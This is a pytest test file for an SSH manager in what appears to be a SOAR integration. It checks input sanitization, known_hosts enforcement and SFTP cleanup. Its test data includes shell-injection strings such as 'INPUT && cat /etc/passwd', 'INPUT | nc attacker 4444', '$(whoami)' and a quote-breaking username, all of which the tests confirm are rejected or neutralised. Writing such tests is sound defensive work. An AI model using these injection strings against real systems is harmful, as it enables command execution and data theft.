# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

from __future__ import annotations

import shlex
from unittest import mock

import paramiko
import pytest

from ssh.core.SshManager import (
    KnownHostsPolicy,
    SshManager,
    SshManagerError,
    UnknownHostKeyError,
    create_ssh_manager,
    sanitize_ip_address,
    sanitize_iptables_chain,
)


@pytest.mark.parametrize(
    ("chain", "expected"),
    [
        ("", ""),
        (None, ""),
        ("   ", ""),
        ("INPUT", "INPUT"),
        ("  OUTPUT  ", "OUTPUT"),
        ("DOCKER-USER", "DOCKER-USER"),
        ("cali-fw-cali1234", "cali-fw-cali1234"),
        ("cali:abcdef0123456789", "cali:abcdef0123456789"),
        ("allow.ssh", "allow.ssh"),
        ("eth0/in", "eth0/in"),
        ("KUBE-SVC-NPX46M4PTMTKRN6Y", "KUBE-SVC-NPX46M4PTMTKRN6Y"),
        ("a" * 200, "a" * 200),
    ],
)
def test_sanitize_iptables_chain_accepts_valid_chains(
    chain: str | None, expected: str
) -> None:
    """Valid chain names (anything iptables itself accepts) pass through unchanged."""
    assert sanitize_iptables_chain(chain) == expected


@pytest.mark.parametrize(
    "chain",
    [
        "INPUT; id",
        "INPUT && cat /etc/passwd",
        "INPUT | nc attacker 4444",
        "INPUT\nid",
        "INPUT OUTPUT",
        "-F",
        "--flush",
        "!INPUT",
    ],
)
def test_sanitize_iptables_chain_rejects_what_iptables_rejects(chain: str) -> None:
    """Whitespace and option-like values are rejected before any SSH connection."""
    with pytest.raises(SshManagerError):
        sanitize_iptables_chain(chain)


@pytest.mark.parametrize(
    ("chain", "expected"),
    [
        ("$(whoami)", "'$(whoami)'"),
        ("`id`", "'`id`'"),
        ("INPUT;id", "'INPUT;id'"),
        ("INPUT|id", "'INPUT|id'"),
        ("INPUT&&id", "'INPUT&&id'"),
        ("my$chain", "'my$chain'"),
    ],
)
def test_sanitize_iptables_chain_neutralizes_shell_metacharacters(
    chain: str, expected: str
) -> None:
    """Shell metacharacters without whitespace are single-quoted as one literal argument."""
    assert sanitize_iptables_chain(chain) == expected


@pytest.mark.parametrize(
    ("ip_address", "expected"),
    [
        ("192.168.1.1", "192.168.1.1"),
        (" 192.0.2.0/24 ", "192.0.2.0/24"),
        ("192.0.2.5/24", "192.0.2.5/24"),
        ("192.0.2.0/255.0.0.0", "192.0.2.0/255.0.0.0"),
        ("2001:db8::1", "2001:db8::1"),
        ("2001:db8::/32", "2001:db8::/32"),
        ("1.1.1.1,2.2.2.2", "1.1.1.1,2.2.2.2"),
        ("attacker.example.com", "attacker.example.com"),
    ],
)
def test_sanitize_ip_address_accepts_everything_iptables_accepts(
    ip_address: str, expected: str
) -> None:
    """IPs, CIDRs, dotted masks, comma lists and hostnames pass through verbatim."""
    assert sanitize_ip_address(ip_address) == expected


@pytest.mark.parametrize(
    "ip_address",
    ["1.1.1.1; id;", "1.1.1.1 -j ACCEPT", "-j", "!1.1.1.1", "", "   ", None],
)
def test_sanitize_ip_address_rejects_invalid_values(ip_address: str | None) -> None:
    """Whitespace, option-like, negated and empty values are rejected."""
    with pytest.raises(SshManagerError):
        sanitize_ip_address(ip_address)


@pytest.mark.parametrize(
    ("ip_address", "expected"),
    [("$(id)", "'$(id)'"), ("1.1.1.1;id", "'1.1.1.1;id'")],
)
def test_sanitize_ip_address_neutralizes_shell_metacharacters(
    ip_address: str, expected: str
) -> None:
    """Metacharacters without whitespace are single-quoted, never interpreted."""
    assert sanitize_ip_address(ip_address) == expected


def test_list_iptables_rules_rejects_injection_before_connecting() -> None:
    """A malicious chain must be rejected before any SSH session is opened."""
    manager = SshManager("192.0.2.1", "user", "pass")
    with (
        mock.patch.object(manager, "_create_ssh_client") as create_client,
        mock.patch.object(manager, "_run_command") as run_command,
    ):
        with pytest.raises(SshManagerError):
            manager.list_iptables_rules("INPUT; id")

    create_client.assert_not_called()
    run_command.assert_not_called()


@pytest.mark.parametrize(
    ("chain", "expected_command"),
    [
        ("", "iptables -S"),
        ("INPUT", "iptables -S INPUT"),
        ("DOCKER-USER", "iptables -S DOCKER-USER"),
    ],
)
def test_list_iptables_rules_builds_expected_command(
    chain: str, expected_command: str
) -> None:
    """Valid chains (and the empty default) produce the exact iptables command."""
    manager = SshManager("192.0.2.1", "user", "pass")
    output = mock.MagicMock()
    output.readlines.return_value = ["-P INPUT ACCEPT\n"]
    manager.client = mock.MagicMock()
    with (
        mock.patch.object(manager, "_create_ssh_client"),
        mock.patch.object(
            manager, "_run_command", return_value=(0, output, None)
        ) as run_command,
    ):
        status_code, data_table, _ = manager.list_iptables_rules(chain)

    run_command.assert_called_once_with(expected_command)
    assert status_code == 0
    assert data_table == ["-,Chain,Rule", "-P,INPUT,ACCEPT"]


@pytest.mark.parametrize(
    "ip_address",
    ["1.1.1.1; id;", "1.1.1.1 -j ACCEPT", "-j", "!1.1.1.1", "", None],
)
def test_block_ip_in_iptables_rejects_injection_before_connecting(
    ip_address: str | None,
) -> None:
    """An invalid address must be rejected before any SSH session is opened."""
    manager = SshManager("192.0.2.1", "user", "pass")
    with (
        mock.patch.object(manager, "_create_ssh_client") as create_client,
        mock.patch.object(manager, "_run_command") as run_command,
    ):
        with pytest.raises(SshManagerError):
            manager.block_ip_in_iptables(ip_address)

    create_client.assert_not_called()
    run_command.assert_not_called()


@pytest.mark.parametrize(
    ("ip_address", "expected_arg"),
    [
        ("192.168.1.1", "192.168.1.1"),
        (" 192.0.2.0/24 ", "192.0.2.0/24"),
        ("1.1.1.1;id", "'1.1.1.1;id'"),
        ("$(id)", "'$(id)'"),
    ],
)
def test_block_ip_in_iptables_builds_expected_commands(
    ip_address: str, expected_arg: str
) -> None:
    """Check (-C) then insert (-I) commands are built with the shell-safe address."""
    manager = SshManager("192.0.2.1", "user", "pass")
    manager.client = mock.MagicMock()
    with (
        mock.patch.object(manager, "_create_ssh_client"),
        mock.patch.object(
            manager,
            "_run_command",
            side_effect=[(1, None, None), (0, None, None)],
        ) as run_command,
    ):
        _, status_code = manager.block_ip_in_iptables(ip_address)

    assert run_command.call_args_list == [
        mock.call(f"iptables -C INPUT -s {expected_arg} -j DROP"),
        mock.call(f"iptables -I INPUT -s {expected_arg} -j DROP"),
    ]
    assert status_code == 0


def test_block_ip_in_iptables_skips_insert_when_rule_exists() -> None:
    """If the DROP rule already exists (-C returns 0), no insert command is run."""
    manager = SshManager("192.0.2.1", "user", "pass")
    manager.client = mock.MagicMock()
    with (
        mock.patch.object(manager, "_create_ssh_client"),
        mock.patch.object(
            manager, "_run_command", return_value=(0, None, None)
        ) as run_command,
    ):
        message, _ = manager.block_ip_in_iptables("192.168.1.1")

    run_command.assert_called_once_with("iptables -C INPUT -s 192.168.1.1 -j DROP")
    assert "Already blocking" in message


def _run_manager_method(method_name: str, value: str) -> str:
    """Call an SshManager method with mocked SSH and return the command it ran."""
    manager = SshManager("192.0.2.1", "user", "pass")
    manager.client = mock.MagicMock()
    with (
        mock.patch.object(manager, "_create_ssh_client"),
        mock.patch.object(
            manager, "_run_command", return_value=(0, None, None)
        ) as run_command,
    ):
        getattr(manager, method_name)(value)

    run_command.assert_called_once()
    return run_command.call_args.args[0]


@pytest.mark.parametrize(
    ("username", "expected_args"),
    [
        ("bob", ["pkill", "-KILL", "-u", "bob"]),
        ("bob'; id; '", ["pkill", "-KILL", "-u", "bob'; id; '"]),
        ("$(id)", ["pkill", "-KILL", "-u", "$(id)"]),
    ],
)
def test_logoff_user_passes_username_as_single_argument(
    username: str, expected_args: list[str]
) -> None:
    """The username is always one literal argument, even with quotes or metacharacters."""
    command = _run_manager_method("logoff_user", username)
    assert shlex.split(command) == expected_args


@pytest.mark.parametrize(
    ("process", "expected_command"),
    [
        ("1234", "kill -9 1234"),
        ("nginx", "pkill nginx"),
        ("-f nginx", "pkill -f nginx"),
        ("sshd; id", "pkill 'sshd;' id"),
        ("$(id)", "pkill '$(id)'"),
    ],
)
def test_terminate_process_keeps_arguments_and_neutralizes_shell(
    process: str, expected_command: str
) -> None:
    """Normal values build the same command as before; metacharacters stay literal."""
    assert _run_manager_method("terminate_process", process) == expected_command


@pytest.mark.parametrize(
    ("wait_time", "expected_command"),
    [
        ("now", "shutdown -h now"),
        ("+5", "shutdown -h +5"),
        ("+5 going down", "shutdown -h +5 going down"),
        ("now; id", "shutdown -h 'now;' id"),
        ("`id`", "shutdown -h '`id`'"),
    ],
)
def test_shutdown_keeps_arguments_and_neutralizes_shell(
    wait_time: str, expected_command: str
) -> None:
    """Normal values build the same command as before; metacharacters stay literal."""
    assert _run_manager_method("shutdown", wait_time) == expected_command


def test_shell_escape_arguments_rejects_unbalanced_quotes() -> None:
    """Unbalanced quotes are rejected before any SSH session is opened."""
    manager = SshManager("192.0.2.1", "user", "pass")
    with (
        mock.patch.object(manager, "_create_ssh_client") as create_client,
        mock.patch.object(manager, "_run_command") as run_command,
    ):
        with pytest.raises(SshManagerError):
            manager.shutdown("+5 'going down")

    run_command.assert_not_called()
    create_client.assert_not_called()


@pytest.fixture(scope="module")
def sample_rsa_key() -> paramiko.RSAKey:
    """Generate a real Paramiko RSA host key once for the test module."""
    return paramiko.RSAKey.generate(2048)


@pytest.fixture(scope="module")
def other_rsa_key() -> paramiko.RSAKey:
    """Generate a second distinct Paramiko RSA host key for mismatch tests."""
    return paramiko.RSAKey.generate(2048)


def _openssh_pubkey(key: paramiko.PKey) -> str:
    return f"{key.get_name()} {key.get_base64()}"


@pytest.mark.parametrize("known_hosts", [None, "", "   "])
def test_configure_host_key_policy_falls_back_to_autoadd_when_omitted(
    known_hosts: str | None,
) -> None:
    """When Known Hosts is omitted or blank, legacy AutoAddPolicy is preserved."""
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=known_hosts)
    with mock.patch.object(manager.client, "connect"):
        manager._create_ssh_client()

    assert isinstance(manager.client._policy, paramiko.AutoAddPolicy)


def test_configure_host_key_policy_with_known_hosts_uses_known_hosts_policy(
    sample_rsa_key: paramiko.RSAKey,
    other_rsa_key: paramiko.RSAKey,
) -> None:
    """Valid comma-separated known_hosts entries clear stale keys and enforce KnownHostsPolicy."""
    known_hosts = ", ".join(
        [
            f"192.0.2.1,ssh-host.internal {_openssh_pubkey(sample_rsa_key)}",
            f"[192.0.2.2]:2222 {_openssh_pubkey(other_rsa_key)}",
        ]
    )
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=known_hosts)
    manager.client.get_host_keys().add("stale.host", sample_rsa_key.get_name(), sample_rsa_key)

    with mock.patch.object(manager.client, "connect") as connect_mock:
        manager._create_ssh_client()

    assert isinstance(manager.client._policy, KnownHostsPolicy)
    assert manager.client.get_host_keys().lookup("stale.host") is None
    assert manager.client._policy.matching_keys("192.0.2.1") == [sample_rsa_key]
    assert manager.client._policy.matching_keys("ssh-host.internal") == [sample_rsa_key]
    assert manager.client._policy.matching_keys("[192.0.2.2]:2222") == [other_rsa_key]
    # Matching key is accepted without error; mismatched key raises BadHostKeyException.
    manager.client._policy.missing_host_key(manager.client, "192.0.2.1", sample_rsa_key)
    with pytest.raises(paramiko.BadHostKeyException):
        manager.client._policy.missing_host_key(manager.client, "192.0.2.1", other_rsa_key)
    # RSA-only entry restricts negotiated key algorithms to RSA variants (BUG-3).
    disabled = connect_mock.call_args.kwargs["disabled_algorithms"]["keys"]
    assert "ssh-ed25519" in disabled
    assert "rsa-sha2-512" not in disabled
    assert "rsa-sha2-256" not in disabled
    assert "ssh-rsa" not in disabled


def test_known_hosts_policy_rejects_unknown_host_when_known_hosts_configured(
    sample_rsa_key: paramiko.RSAKey,
    other_rsa_key: paramiko.RSAKey,
) -> None:
    """When Known Hosts is configured, unknown hosts trigger UnknownHostKeyError (SSHException)."""
    manager = SshManager("192.0.2.99", "user", "pass", known_hosts=f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)}")
    with mock.patch.object(manager.client, "connect") as connect_mock:
        manager._create_ssh_client()

    assert "disabled_algorithms" not in connect_mock.call_args.kwargs
    with pytest.raises(UnknownHostKeyError, match="not found in known_hosts"):
        manager.client._policy.missing_host_key(manager.client, "192.0.2.99", other_rsa_key)


def test_no_acceptable_host_key_raises_unknown_host_key_error(
    sample_rsa_key: paramiko.RSAKey,
) -> None:
    """Server offering no key matching configured algorithms closes SSH and fails with 'does not match'."""
    manager = SshManager(
        "192.0.2.1",
        "user",
        "pass",
        port=2224,
        known_hosts=f"[192.0.2.1]:2224 {_openssh_pubkey(sample_rsa_key)}",
    )
    with (
        mock.patch.object(
            manager.client,
            "connect",
            side_effect=paramiko.SSHException("Incompatible ssh server (no acceptable host key)"),
        ),
        mock.patch.object(manager.client, "close") as close_mock,
        pytest.raises(UnknownHostKeyError, match="does not match"),
    ):
        manager._create_ssh_client()

    close_mock.assert_called_once()


@pytest.mark.parametrize("delimiter", [", ", ","])
def test_configure_host_key_policy_supports_comma_delimiters(
    sample_rsa_key: paramiko.RSAKey,
    other_rsa_key: paramiko.RSAKey,
    delimiter: str,
) -> None:
    """Known Hosts accepts entries separated by commas while preserving host aliases."""
    known_hosts = (
        f"192.0.2.1,ssh-host.internal {_openssh_pubkey(sample_rsa_key)}"
        f"{delimiter}"
        f"[192.0.2.2]:2222 {_openssh_pubkey(other_rsa_key)}"
    )
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=known_hosts)
    with mock.patch.object(manager.client, "connect"):
        manager._create_ssh_client()

    assert isinstance(manager.client._policy, KnownHostsPolicy)
    assert manager.client._policy.matching_keys("192.0.2.1") == [sample_rsa_key]
    assert manager.client._policy.matching_keys("ssh-host.internal") == [sample_rsa_key]
    assert manager.client._policy.matching_keys("[192.0.2.2]:2222") == [other_rsa_key]


def test_known_hosts_policy_supports_key_rollover_regardless_of_order(
    sample_rsa_key: paramiko.RSAKey,
    other_rsa_key: paramiko.RSAKey,
) -> None:
    """Two keys of the same type for one host are both accepted regardless of order (BUG-6)."""
    for first_key, second_key in (
        (sample_rsa_key, other_rsa_key),
        (other_rsa_key, sample_rsa_key),
    ):
        known_hosts = (
            f"192.0.2.1 {_openssh_pubkey(first_key)}, "
            f"192.0.2.1 {_openssh_pubkey(second_key)}"
        )
        manager = SshManager("192.0.2.1", "user", "pass", known_hosts=known_hosts)
        with mock.patch.object(manager.client, "connect"):
            manager._create_ssh_client()

        manager.client._policy.missing_host_key(manager.client, "192.0.2.1", sample_rsa_key)
        manager.client._policy.missing_host_key(manager.client, "192.0.2.1", other_rsa_key)


def test_known_hosts_supports_trailing_comment_with_comma(
    sample_rsa_key: paramiko.RSAKey,
    other_rsa_key: paramiko.RSAKey,
) -> None:
    """Trailing comments containing commas are not split as new entries (BUG-5)."""
    known_hosts = (
        f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)} root@mock, rotated, "
        f"192.0.2.2 {_openssh_pubkey(other_rsa_key)} ops, primary"
    )
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=known_hosts)
    with mock.patch.object(manager.client, "connect"):
        manager._create_ssh_client()

    assert manager.client._policy.matching_keys("192.0.2.1") == [sample_rsa_key]
    assert manager.client._policy.matching_keys("192.0.2.2") == [other_rsa_key]


def test_known_hosts_supports_trailing_comment_with_key_type_word(
    sample_rsa_key: paramiko.RSAKey,
) -> None:
    """Trailing comments mentioning a key type name do not false-positive (BUG-8 / KH-18e)."""
    known_hosts = (
        f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)} replaced the old ssh-ed25519 key\n"
    )
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=known_hosts)
    with mock.patch.object(manager.client, "connect"):
        manager._create_ssh_client()

    assert manager.client._policy.matching_keys("192.0.2.1") == [sample_rsa_key]


def test_known_hosts_supports_double_spaces_and_hashed_hostnames(
    sample_rsa_key: paramiko.RSAKey,
) -> None:
    """Double spaces between fields (O5) and valid hashed hostnames are supported."""
    hashed_host = paramiko.HostKeys.hash_host("192.0.2.1")
    known_hosts = f"{hashed_host}  {sample_rsa_key.get_name()}  {sample_rsa_key.get_base64()}"
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=known_hosts)
    with mock.patch.object(manager.client, "connect"):
        manager._create_ssh_client()

    assert manager.client._policy.matching_keys("192.0.2.1") == [sample_rsa_key]


def test_malformed_hashed_hostname_raises_before_connecting(
    sample_rsa_key: paramiko.RSAKey,
) -> None:
    """Malformed hashed hostnames (|1|abc|def) fail upfront before connecting (BUG-4)."""
    bad_known_hosts = f"|1|abc|def {_openssh_pubkey(sample_rsa_key)}"
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=bad_known_hosts)
    with mock.patch.object(manager.client, "connect") as connect_mock:
        with pytest.raises(SshManagerError, match="hashed hostname"):
            manager._create_ssh_client()

    connect_mock.assert_not_called()


def test_space_separated_multiple_keys_raises_before_connecting(
    sample_rsa_key: paramiko.RSAKey,
    other_rsa_key: paramiko.RSAKey,
) -> None:
    """Flattened space-separated multi-key paste without commas fails closed."""
    flattened = (
        f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)} "
        f"192.0.2.1 {_openssh_pubkey(other_rsa_key)}"
    )
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=flattened)
    with mock.patch.object(manager.client, "connect") as connect_mock:
        with pytest.raises(SshManagerError, match="separated by commas"):
            manager._create_ssh_client()

    connect_mock.assert_not_called()


@pytest.mark.parametrize(
    "bad_known_hosts",
    [
        "192.0.2.1 bad-line",
        "192.0.2.1 ssh-rsa invalid_base64!!!",
        "192.0.2.1 ssh-rsa AAAAB3NzaC1yc2E=",
        "192.0.2.1 unknown-algo AAAAB3NzaC1yc2E=",
        "# no entries",
        "# 192.0.2.1:22 SSH-2.0-OpenSSH_9.2p1 192.0.2.1 ssh-rsa AAAAB3NzaC1yc2E=",
        ",,,",
    ],
)
def test_invalid_known_hosts_raises_before_connecting(bad_known_hosts: str) -> None:
    """Malformed, comment-only, or flattened banner known_hosts values fail closed without connecting."""
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=bad_known_hosts)
    with mock.patch.object(manager.client, "connect") as connect_mock:
        with pytest.raises(SshManagerError, match="Known Hosts"):
            manager._create_ssh_client()

    connect_mock.assert_not_called()


def test_newline_separated_known_hosts_raises_before_connecting(
    sample_rsa_key: paramiko.RSAKey,
    other_rsa_key: paramiko.RSAKey,
) -> None:
    """Newline-separated Known Hosts values are rejected cleanly before connecting."""
    multiline_known_hosts = (
        f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)}\n"
        f"192.0.2.2 {_openssh_pubkey(other_rsa_key)}"
    )
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=multiline_known_hosts)
    with mock.patch.object(manager.client, "connect") as connect_mock:
        with pytest.raises(SshManagerError, match="newlines are not supported"):
            manager._create_ssh_client()

    connect_mock.assert_not_called()


@pytest.mark.parametrize("delimiter", [", ", ","])
def test_invalid_second_known_hosts_entry_raises_before_connecting(
    sample_rsa_key: paramiko.RSAKey,
    delimiter: str,
) -> None:
    """A malformed second entry after a valid first entry raises SshManagerError."""
    bad_known_hosts = (
        f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)}{delimiter}192.0.2.2 bad-line"
    )
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=bad_known_hosts)
    with mock.patch.object(manager.client, "connect") as connect_mock:
        with pytest.raises(SshManagerError, match="Known Hosts"):
            manager._create_ssh_client()

    connect_mock.assert_not_called()


def test_create_sftp_client_uses_configured_ssh_client() -> None:
    """SFTP connections reuse _create_ssh_client() so host key validation applies."""
    manager = SshManager("192.0.2.1", "user", "pass")
    mock_sftp = mock.MagicMock()
    with (
        mock.patch.object(manager, "_create_ssh_client") as create_ssh,
        mock.patch.object(manager.client, "open_sftp", return_value=mock_sftp),
    ):
        result = manager._create_sftp_client()

    create_ssh.assert_called_once()
    assert result is mock_sftp


def test_get_file_closes_remote_file_and_clients() -> None:
    """get_file uses a context manager on the remote file and closes both clients."""
    manager = SshManager("192.0.2.1", "user", "pass")
    mock_sftp = mock.MagicMock()
    mock_remote_file = mock.MagicMock()
    mock_remote_file.read.return_value = b"hello"
    mock_sftp.open.return_value.__enter__.return_value = mock_remote_file

    with (
        mock.patch.object(manager, "_create_sftp_client", return_value=mock_sftp),
        mock.patch.object(manager.client, "close") as close_ssh,
    ):
        encoded = manager.get_file("/tmp/sample.txt")

    assert encoded == b"aGVsbG8=\n"
    mock_sftp.open.assert_called_once_with("/tmp/sample.txt", mode="rb")
    mock_sftp.open.return_value.__exit__.assert_called_once()
    mock_sftp.close.assert_called_once()
    close_ssh.assert_called_once()


def test_upload_file_closes_remote_file_and_clients() -> None:
    """upload_file uses a context manager on the remote file and closes both clients."""
    manager = SshManager("192.0.2.1", "user", "pass")
    mock_sftp = mock.MagicMock()
    mock_remote_file = mock.MagicMock()
    mock_sftp.file.return_value.__enter__.return_value = mock_remote_file

    with (
        mock.patch.object(manager, "_create_sftp_client", return_value=mock_sftp),
        mock.patch.object(manager.client, "close") as close_ssh,
    ):
        assert manager.upload_file("aGVsbG8=", "/tmp/out.txt") is True

    mock_sftp.file.assert_called_once_with("/tmp/out.txt", "w+")
    mock_remote_file.write.assert_called_once_with(b"hello")
    mock_sftp.file.return_value.__exit__.assert_called_once()
    mock_sftp.close.assert_called_once()
    close_ssh.assert_called_once()


def test_create_ssh_manager_reads_action_and_known_hosts_params() -> None:
    """create_ssh_manager extracts action parameters and integration Known Hosts."""
    siemplify = mock.MagicMock()
    with (
        mock.patch("ssh.core.SshManager.extract_action_param") as mock_extract_action,
        mock.patch("ssh.core.SshManager.extract_configuration_param") as mock_extract_config,
    ):
        mock_extract_action.side_effect = lambda _s, param_name, **kwargs: {
            "Remote Server": "192.0.2.5",
            "Remote Username": "admin",
            "Remote Password": " secret ",
            "Remote Port": 2222,
        }[param_name]
        mock_extract_config.return_value = "192.0.2.5 ssh-rsa AAAA"

        manager = create_ssh_manager(siemplify)

    assert manager.server == "192.0.2.5"
    assert manager.username == "admin"
    assert manager.password == " secret "
    assert manager.port == 2222
    assert manager.known_hosts == "192.0.2.5 ssh-rsa AAAA"
    mock_extract_action.assert_any_call(
        siemplify,
        param_name="Remote Password",
        is_mandatory=True,
        remove_whitespaces=False,
    )
    mock_extract_config.assert_called_once_with(
        siemplify, provider_name="SSH", param_name="Known Hosts", default_value=""
    )


def test_create_ssh_manager_defaults_port_to_22_and_empty_known_hosts() -> None:
    """create_ssh_manager defaults Remote Port to 22 and treats empty Known Hosts as None."""
    siemplify = mock.MagicMock()
    with (
        mock.patch("ssh.core.SshManager.extract_action_param") as mock_extract_action,
        mock.patch("ssh.core.SshManager.extract_configuration_param") as mock_extract_config,
    ):
        mock_extract_action.side_effect = lambda _s, param_name, **kwargs: {
            "Remote Server": "192.0.2.5",
            "Remote Username": "admin",
            "Remote Password": "secret",
            "Remote Port": kwargs.get("default_value", 22),
        }[param_name]
        mock_extract_config.return_value = ""

        manager = create_ssh_manager(siemplify)

    assert manager.port == 22
    assert manager.known_hosts is None


def test_create_ssh_client_closes_client_on_ssh_exception(sample_rsa_key: paramiko.RSAKey) -> None:
    """_create_ssh_client closes the Paramiko client before re-raising SSHException."""
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)}")
    with (
        mock.patch.object(
            manager.client,
            "connect",
            side_effect=UnknownHostKeyError("Server '192.0.2.1' not found in known_hosts"),
        ),
        mock.patch.object(manager.client, "close") as close_mock,
        pytest.raises(UnknownHostKeyError, match="not found in known_hosts"),
    ):
        manager._create_ssh_client()

    close_mock.assert_called_once()


def test_create_sftp_client_closes_ssh_client_on_open_sftp_failure(sample_rsa_key: paramiko.RSAKey) -> None:
    """_create_sftp_client closes the underlying SSH client if open_sftp() raises."""
    manager = SshManager("192.0.2.1", "user", "pass", known_hosts=f"192.0.2.1 {_openssh_pubkey(sample_rsa_key)}")
    with (
        mock.patch.object(manager.client, "connect"),
        mock.patch.object(manager.client, "open_sftp", side_effect=paramiko.SSHException("sftp failed")),
        mock.patch.object(manager.client, "close") as close_mock,
        pytest.raises(paramiko.SSHException, match="sftp failed"),
    ):
        manager._create_sftp_client()

    close_mock.assert_called_once()


@pytest.mark.parametrize(
    ("module_name", "method_name", "params", "expected_action"),
    [
        ("BlockIPAddressInIptables", "block_ip_in_iptables", {"Block IP Address": "192.0.2.50"}, "Block IP Address in iptables"),
        ("DeleteFirewallRule", "delete_iptables_rule", {"IPtables Rule": "INPUT -s 192.0.2.50 -j DROP"}, "Delete Firewall Rule"),
        ("ExecuteProgram", "execute_program", {"Remote Program Path": "/bin/true"}, "Execute Program"),
        ("ListConnections", "list_connections", {}, "List Connections"),
        ("ListProcesses", "list_process", {}, "List Processes"),
        ("ListiptablesRules", "list_iptables_rules", {"Chain": "INPUT"}, "List iptables Rules"),
        ("LogoffUser", "logoff_user", {"Logoff Username": "alice"}, "Logoff User"),
        ("RebootMachine", "reboot", {}, "Reboot Machine"),
        ("RunCommand", "run_command", {"Command": "whoami"}, "Run Command"),
        ("ShutdownMachine", "shutdown", {"Wait Time": "0"}, "Shutdown Machine"),
        ("TerminateProcess", "terminate_process", {"PROCESS": "1234"}, "Terminate Process"),
    ],
)
def test_ssh_actions_fail_gracefully_on_known_hosts_error(
    module_name: str,
    method_name: str,
    params: dict[str, str],
    expected_action: str,
) -> None:
    """All 11 SSH actions build SshManager via create_ssh_manager and fail cleanly on SSH_KNOWN_HOSTS_ERRORS."""
    import importlib

    from soar_sdk.ScriptResult import EXECUTION_STATE_FAILED

    action_mod = importlib.import_module(f"ssh.actions.{module_name}")
    mock_siemplify = mock.MagicMock()
    mock_siemplify.parameters = params
    mock_manager = mock.MagicMock()
    getattr(mock_manager, method_name).side_effect = UnknownHostKeyError("Server '192.0.2.1' not found in known_hosts")

    with (
        mock.patch.object(action_mod, "SiemplifyAction", return_value=mock_siemplify),
        mock.patch.object(action_mod, "create_ssh_manager", return_value=mock_manager) as create_mock,
    ):
        action_mod.main()

    create_mock.assert_called_once_with(mock_siemplify)
    output_message, result, status = mock_siemplify.end.call_args[0]
    assert result == "False"
    assert status == EXECUTION_STATE_FAILED
    assert expected_action in output_message
    assert "not found in known_hosts" in output_message
